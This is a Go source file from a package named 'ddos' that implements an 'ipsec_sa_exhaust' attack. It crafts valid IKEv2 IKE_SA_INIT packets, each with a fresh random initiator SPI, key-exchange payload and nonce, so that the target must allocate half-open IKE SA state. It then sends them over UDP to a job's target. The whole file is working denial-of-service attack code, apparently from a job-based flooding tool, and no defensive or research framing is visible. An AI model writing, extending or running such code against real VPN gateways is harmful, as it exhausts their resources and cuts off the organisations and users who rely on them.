package ddos

import (
	"context"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"strconv"
	"strings"
)

type ikev2Proposal struct {
	encID     uint16
	keyLen    int
	integrity bool
}

func parseIKETransform(name string) (ikev2Proposal, error) {
	switch strings.ToLower(strings.TrimSpace(name)) {
	case "", "aes128-sha256":
		return ikev2Proposal{encID: 12, keyLen: 128, integrity: true}, nil
	case "aes256-sha256":
		return ikev2Proposal{encID: 12, keyLen: 256, integrity: true}, nil
	case "chacha20poly1305":
		return ikev2Proposal{encID: 28, integrity: false}, nil
	default:
		return ikev2Proposal{}, fmt.Errorf("ipsec.transform must be aes128-sha256, aes256-sha256 or chacha20poly1305")
	}
}

func parseSPIRange(text string) (uint64, uint64, error) {
	text = strings.TrimSpace(text)
	if text == "" {
		text = "1-65535"
	}
	parts := strings.Split(text, "-")
	if len(parts) != 2 {
		return 0, 0, fmt.Errorf("ipsec.spi_range must be MIN-MAX")
	}
	parse := func(s string) (uint64, error) {
		s = strings.TrimSpace(s)
		s = strings.TrimPrefix(strings.TrimPrefix(s, "0x"), "0X")
		base := 10
		if strings.HasPrefix(strings.TrimSpace(parts[0]), "0x") || strings.HasPrefix(strings.TrimSpace(parts[0]), "0X") {
			base = 16
		}
		return strconv.ParseUint(s, base, 64)
	}
	lo, err := parse(parts[0])
	if err != nil {
		return 0, 0, fmt.Errorf("invalid ipsec.spi_range minimum")
	}
	hi, err := parse(parts[1])
	if err != nil {
		return 0, 0, fmt.Errorf("invalid ipsec.spi_range maximum")
	}
	if lo == 0 || hi < lo {
		return 0, 0, fmt.Errorf("ipsec.spi_range requires 1 <= MIN <= MAX")
	}
	// Keep the random range arithmetic bounded while still allowing large SPI
	// pools. A range wider than 2^32 is reduced to a random 32-bit window.
	if hi-lo > (uint64(1)<<32)-1 {
		hi = lo + (uint64(1) << 32) - 1
	}
	return lo, hi, nil
}

func chooseSPI(lo, hi uint64) (uint64, error) {
	width := hi - lo + 1
	var b [8]byte
	if _, err := rand.Read(b[:]); err != nil {
		return 0, err
	}
	return lo + binary.BigEndian.Uint64(b[:])%width, nil
}

func ikeTransform(typ byte, id uint16, keyLen int) []byte {
	length := 8
	if keyLen > 0 {
		length = 12
	}
	t := make([]byte, length)
	// Next payload is Transform (3) for all but the final transform; the
	// caller patches the last transform's next-payload byte to zero.
	t[0] = 3
	binary.BigEndian.PutUint16(t[2:4], uint16(length))
	t[4] = typ
	t[5] = 0
	binary.BigEndian.PutUint16(t[6:8], id)
	if keyLen > 0 {
		binary.BigEndian.PutUint16(t[8:10], 0x800e) // Key Length attribute
		binary.BigEndian.PutUint16(t[10:12], uint16(keyLen))
	}
	return t
}

// buildIKEv2SAInit builds a syntactically valid IKEv2 IKE_SA_INIT request with
// an ESP proposal, random 2048-bit MODP key exchange payload and 32-byte nonce.
// Each call uses a new initiator SPI so a responder must allocate independent
// half-open IKE SA state.
func buildIKEv2SAInit(initiatorSPI uint64, transform string) ([]byte, error) {
	if initiatorSPI == 0 {
		return nil, fmt.Errorf("initiator SPI must be non-zero")
	}
	prop, err := parseIKETransform(transform)
	if err != nil {
		return nil, err
	}
	var transforms []byte
	enc := ikeTransform(1, prop.encID, prop.keyLen)
	transforms = append(transforms, enc...)
	count := 1
	if prop.integrity {
		integrity := ikeTransform(3, 12, 0) // AUTH_HMAC_SHA2_256_128
		transforms = append(transforms, integrity...)
		count++
	}
	prf := ikeTransform(4, 5, 0) // PRF_HMAC_SHA2_256
	transforms = append(transforms, prf...)
	count++
	transforms[len(transforms)-8] = 0 // last transform: next payload none

	proposalLen := 12 + len(transforms)
	propBytes := make([]byte, proposalLen)
	propBytes[0], propBytes[1] = 0, 0
	binary.BigEndian.PutUint16(propBytes[2:4], uint16(proposalLen))
	propBytes[4] = 1 // proposal number
	propBytes[5] = 3 // Protocol ID ESP
	propBytes[6] = 4 // SPI size
	propBytes[7] = byte(count)
	_, _ = rand.Read(propBytes[8:12]) // child SPI for this proposal
	copy(propBytes[12:], transforms)

	saLen := 4 + len(propBytes)
	sa := make([]byte, saLen)
	sa[0] = 34 // next payload: KE
	binary.BigEndian.PutUint16(sa[2:4], uint16(saLen))
	copy(sa[4:], propBytes)

	keLen := 4 + 4 + 256
	ke := make([]byte, keLen)
	ke[0] = 40 // Nonce
	binary.BigEndian.PutUint16(ke[2:4], uint16(keLen))
	binary.BigEndian.PutUint16(ke[4:6], 14) // 2048-bit MODP group
	// For MODP groups, the public value is represented as an unsigned
	// fixed-length big-endian integer; force top bit clear for a valid residue.
	if _, err := rand.Read(ke[8:]); err != nil {
		return nil, err
	}
	ke[8] &^= 0x80
	if ke[8] == 0 && ke[9] == 0 {
		ke[9] = 1
	}

	nonceLen := 4 + 32
	nonce := make([]byte, nonceLen)
	nonce[0] = 0
	binary.BigEndian.PutUint16(nonce[2:4], uint16(nonceLen))
	if _, err := rand.Read(nonce[4:]); err != nil {
		return nil, err
	}

	total := 28 + len(sa) + len(ke) + len(nonce)
	msg := make([]byte, total)
	binary.BigEndian.PutUint64(msg[0:8], initiatorSPI)
	msg[16] = 33 // SA
	msg[17] = 0x20
	msg[18] = 34 // IKE_SA_INIT
	msg[19] = 0x08
	binary.BigEndian.PutUint32(msg[24:28], uint32(total))
	off := 28
	copy(msg[off:], sa)
	off += len(sa)
	copy(msg[off:], ke)
	off += len(ke)
	copy(msg[off:], nonce)
	return msg, nil
}

// ValidateIPSecRequest validates the range/transform before job acceptance.
func ValidateIPSecRequest(req *JobRequest, method string) error {
	if method != "ipsec_sa_exhaust" {
		return nil
	}
	probe := &job{req: *req}
	if _, err := buildIPSecPacket(probe); err != nil {
		return fmt.Errorf("%w: %v", ErrInvalid, err)
	}
	return nil
}

func buildIPSecPacket(j *job) ([]byte, error) {
	lo, hi, err := parseSPIRange(optStr(j, "ipsec", "spi_range", "1-65535"))
	if err != nil {
		return nil, err
	}
	spi, err := chooseSPI(lo, hi)
	if err != nil {
		return nil, err
	}
	return buildIKEv2SAInit(spi, optStr(j, "ipsec", "transform", "aes128-sha256"))
}

func sendIPSecPacket(ctx context.Context, j *job) (int, error) {
	msg, err := buildIPSecPacket(j)
	if err != nil {
		return 0, err
	}
	j.ipsecMu.Lock()
	if j.ipsecConn == nil {
		addr, resolveErr := net.ResolveUDPAddr("udp4", j.req.Target)
		if resolveErr != nil {
			j.ipsecMu.Unlock()
			return 0, resolveErr
		}
		conn, dialErr := net.DialUDP("udp4", nil, addr)
		if dialErr != nil {
			j.ipsecMu.Unlock()
			return 0, dialErr
		}
		j.ipsecConn = conn
		j.connsOpened.Add(1)
	}
	c := j.ipsecConn
	j.ipsecMu.Unlock()
	n, err := c.Write(msg)
	if err != nil {
		return 0, err
	}
	return n, nil
}
